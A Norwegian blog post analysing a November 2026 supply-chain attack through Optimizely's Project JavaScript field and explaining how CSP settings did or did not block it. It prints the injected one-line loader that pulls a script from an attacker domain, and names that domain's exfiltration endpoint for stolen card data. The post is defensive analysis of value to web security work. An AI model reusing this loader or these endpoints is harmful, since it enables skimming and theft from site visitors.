---
title: "Optimizely-angrepet: tredjepartsskriptet ble våpenet, og CSP var det som skilte"
date: 2026-12-06
category: Sikkerhet
tags:
  - csp
  - supply-chain
  - javascript
  - tredjepart
  - optimizely
  - skimmer
tldr: "16. november skrev en uautorisert part ondsinnet JavaScript inn i Optimizelys Project JavaScript-felt og serverte det til 178 organisasjoner fra cdn.optimizely.com, med Optimizelys eget sertifikat. Ingen av nettstedene var kompromittert selv. Bare 24 av dem — 15 prosent — hadde en CSP som blokkerte payloaden."
lang: nb
draft: false
---

Optimizely Web fungerer slik: hver kunde laster et JavaScript-snippet fra `cdn.optimizely.com`. Snippetet inneholder Optimizelys kode, kundens eksperimenter, og et felt som heter **Project JavaScript** — egen kode kunden skriver selv, som kjører på hver side.

Den 16. november 2026 skrev en uautorisert part sin egen kode inn i det feltet.

Resten av snippetet var urørt. Filen ble fortsatt servert fra `cdn.optimizely.com`, med Optimizelys sertifikat, fra en vert som hvert eneste rammet nettsted allerede hadde hvitelistet. Her er hele tillegget i Zooms snippet:

```js
"projectJS": function(){(function(){try{var s=document.createElement('script');
s.src='https://1688360.cc/track.js';s.async=true;
(document.head||document.documentElement).appendChild(s);}catch(e){}})();
```

Det er den komplette angrepskjeden i én linje. Nettstedet var ikke hacket. Ingen server var kompromittert. En tredjepart la tilfeldigvis noe i en konfigurasjonsfil.

## Omfanget

Report URI hentet 1 611 distinkte Optimizely-snippets og fant ondsinnet kode i **188 av dem, tilhørende 178 organisasjoner**. Blant dem BBC, CNN, Zoom, Salesforce, GitLab, IKEA, HSBC, Equifax, Air France-KLM, Peacock og Ledger — fordelingsmessig dominert av bank og finans (32) og teknologi/SaaS (23).

Optimizelys egen hendelsesrapport bekrefter forløpet: første ondsinnede kode skrevet 07:51 UTC, oppdaget 13:34, sårbarheten lukket 16:10, all injisert kode fjernet 22:24.

## Hva som skiller denne fra en vanlig XSS

CSP beskytter mot XSS ved å begrense hvorfra en side får laste kode. Optimizely-angrepet omgår hele den modellen, fordi koden kom *fra den klarerte verten*. Ingen CSP-verdi for `script-src` kunne skilt det ondsinnede snippetet fra det legitime — det var samme fil, samme domene, samme sertifikat.

Det som faktisk skilte, var hva payloaden trengte *videre*. `track.js` skulle lastes fra `1688360.cc`, og de stjålne dataene skulle sendes til samme domene. Det er utgående trafikk, og det er noe CSP kan begrense.

Report URIs gjennomgang av de 178 nettstedene deler dem i fire:

- **68 hadde ingen CSP i det hele tatt**
- **50 hadde en CSP som slapp gjennom både payloaden og datatyveriet**
- **17 slapp payloaden inn, men blokkerte datatyveriet via `connect-src`**
- **24 (15 %) blokkerte payloaden helt**

De 24 var de eneste som faktisk ble beskyttet. Det som kjennetegnet dem, var en restriktiv `script-src` — en liste over vertene siden faktisk trenger. Da blokkeres `1688360.cc`, fordi den ikke står der.

## De to innstillingene som slapp den gjennom

To vanlige CSP-oppsett gjorde jobben sin motsatt:

**`'strict-dynamic'`** gjør at alt en klarert script-tag setter inn, også blir klarert. Det er nødvendig for tag managers og dynamisk lastede bundles — og det betyr at når det klarerte Optimizely-snippetet legger inn `track.js`, er koden automatisk klarert. «Trusted JavaScript doesn't always remain trustworthy» er nettopp dette: tilliten ble videresendt blindt.

**`'unsafe-eval'`** åpner for `eval()`. Report URI fant tre varianter av injeksjonen, og den tredje var en full inline-kopi av payloaden som kjører gjennom `eval` *hvis* det eksterne scriptet er blokkert. HSBC er eksemplet: CSP-en blokkerte `track.js` og datatyveriet, men inline-kopien kjørte likevel. Optimizelys egen dokumentasjon anbefaler kundene å tillate `'unsafe-eval'`. Det er en dokumentasjonsanbefaling som i praksis nøytraliserer en del av CSP-en.

Verdt å merke seg at `connect-src` gjør reell nytte selv når payloaden kjører. De 17 «delvis beskyttede» blokkerte kort-, cookie- og screenshot-tyveriet. Det de ikke stoppet, var adressebyttet — det skjer inne i siden og krever ingen nettverkskall.

## Payloaden

`track.js` ble gjenoppbygd **26 ganger** i løpet av døgnet. Funksjonalitet ble lagt til, aldri fjernet.

- **Krypto-adressebytte** (aktivt fra første bygg): finner gyldige lommebokadresser for BTC, ETH/EVM, TRON, Solana, TON, Litecoin, Bitcoin Cash og Dogecoin, validerer checksum, og bytter dem mot angriperens. Bytter i sidetekst, skjemafelt, lenker og bilder — og i utklippstavlen, på `copy` og via `navigator.clipboard`. Den skanner siden på nytt hver gang DOM-en endres. Kopierer du en adresse fra en rammet side, kan du lime inn angriperens.
- **Kortskimming** (lagt til 13:43): overvåker skjemainnsending og hver `fetch`/XHR-POST, Luhn-validerer kortnummer, og sender kortnummer, utløpsdato og CVV til `1688360.cc/card.php` via `navigator.sendBeacon`. Kort i hostede betalings-iframes (Stripe, Adyen) var utenfor rekkevidde — same-origin-policyen holder dem adskilt.
- **Cookies og skjermbilder**: `document.cookie` (altså ikke `HttpOnly`-merkede cookies) og et html2canvas-skjermbilde, sendt bare på sider der scriptet hadde byttet en lommebokadresse.
- **iOS-exploits**: på iPhone/iPad lastes et andre trinn fra `5vobauua3ojpklx.icu` og `eil786npto9u5bq.icu`. **Coruna** mot iOS 13–17, **DarkSword** mot 18.x, en egen kjede mot 26. Begge er zero-click-kjeder som lenker sammen flere sårbarheter for full kontroll over enheten. Sider på iOS 18.6 eller lavere lastet på nytt hvert 60. sekund for å prøve exploit-kjeden igjen — et synlig symptom.

Angriperens lommebøker fikk inn rundt 7 040 dollar i løpet av ni timer den 16. november, senere oppjustert til om lag 7 150. Det er lite i forhold til hvor mange som ble eksponert, og det illustrerer poenget: skalaen i angrepet (178 toppnettsteder) og utbyttet står i sterkt misforhold.

## Uoverensstemmelsene mellom kildene

To ting er ikke entydig avklart, og det er forskjell mellom hva som er **observert** og hva som er **antatt**:

**Hvordan fikk angriperen skrivetilgang?** Optimizelys rapport sier en sårbarhet i *account signup flow* i Web Experimentation lot angriperen opptre som administrator-brukere, ved å kombinere offentlig informasjon med brute force mot epostadresser — tusenvis av forsøk per rammet kunde. De er eksplisitte på at det **ikke** var et credential breach og at ingen passord ble stjålet. Report URI skrev, før Optimizelys rapport forelå, at de ikke visste hvordan skrivetilgangen var oppnådd. Angriperen hadde ikke tilgang fra én konto til den neste — hvert tilfelle var et eget forsøk.

**Når startet injeksjonen?** Report URI observerte den første injeksjonen i BBCs snippet kl. **04:21** UTC. Optimizelys logg sier første ondsinnede kode ble skrevet kl. **07:51**. Avviket på drøyt tre timer er ikke forklart i noen av rapportene. Report URI dokumenterer en tidligere bølge 13.–16. november via `webshell.lol`, injisert gjennom Kissmetrics-, StorifyMe- og Minute Media-script på andre nettsteder, så noe aktivitet samme aktør kan ha skjedd utenfor det Optimizely selv logger.

## Tallene som ofte siteres feil

Krebs on Security skriver at «median homepage loads at least 22 JavaScript files» og tilskriver det 2025 Web Almanac. **Det tallet er fra 2024-utgaven** — der står det at median mobil-side gjør 22 JavaScript-requests, og median desktop-side 23. I 2025-utgaven finnes ikke det tallet; den måler vekt i kilobyte (632 KB JavaScript i median mobil forside). Konklusjonen blir den samme — forsiden din laster mer tredjepartskode enn du tror — men 2024 og 2025 må ikke blandes.

CSP-adopsjonen er også verdt presisjon. Krebs sier «about 10 percent» av de travleste nettstedene. Report URIs egen tiårsgjennomgang fra **juni 2026** oppgir **170 057 av 819 002 svarere, det vil si 20,8 prosent**, med CSP. Adopsjonen har altså steget siden det lavere tallet ble målt. Og den viktigste nyansen: av de 170 057 CSP-ene inneholder **46,8 prosent `unsafe-inline`** og **41,9 prosent `unsafe-eval`** — direktiver som undergraver nøyaktig den beskyttelsen CSP-en finnes for. Et nettsted kan med rette si «vi har CSP» og samtidig være eksponert for nettopp den angrepsklassen CSP-en skulle stoppe.

## Hva dette betyr i praksis

Nytten av CSP her var ikke å skille ondsinnet fra legitim tredjepartskode — det kan den ikke. Den var å begrense hva som fikk skje *etter* at den ondsinnede koden hadde begynt å kjøre. Konkret: en `script-src` som lister de vertene du faktisk bruker, en `connect-src` som gjør det samme, ingen `unsafe-eval` der du kan unngå det, og CSP-reporting på så du ser forsøkene.

Det er også verdt å merke seg hva som *ikke* hjalp: å hviteliste `cdn.optimizely.com`. Det var den verten som leverte koden. En CSP bygget på «vi stoler på leverandøren» er ingen CSP — den er en liste over hvem som kan angripe deg.

## Kilder

- [Report URI: World's Largest Brands Infected With Malware Via Optimizely](https://blog.report-uri.com/worlds-largest-brands-infected-with-malware-via-optimizely/)
- [Optimizely: Security Incident Initial Report, 17. november 2026 (PDF)](https://pages.optimizely.com/rs/947-RKE-048/images/Security%20Incident%20Report%20-%20Optimizely%20Web%20Experimentation%20-%20Nov%2017%202026.pdf)
- [Krebs on Security: Attackers Used Optimizely to A/B Test Malware on Top Websites](https://krebsonsecurity.com/2026/11/attackers-used-optimizely-to-a-b-test-malware-on-top-websites/)
- [Report URI: 10 Years of Web Security Statistics](https://report-uri.com/research/ten-years-of-web-security)
- [Web Almanac 2024: JavaScript-kapittelet](https://almanac.httparchive.org/en/2024/javascript)
- [MDN: Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)
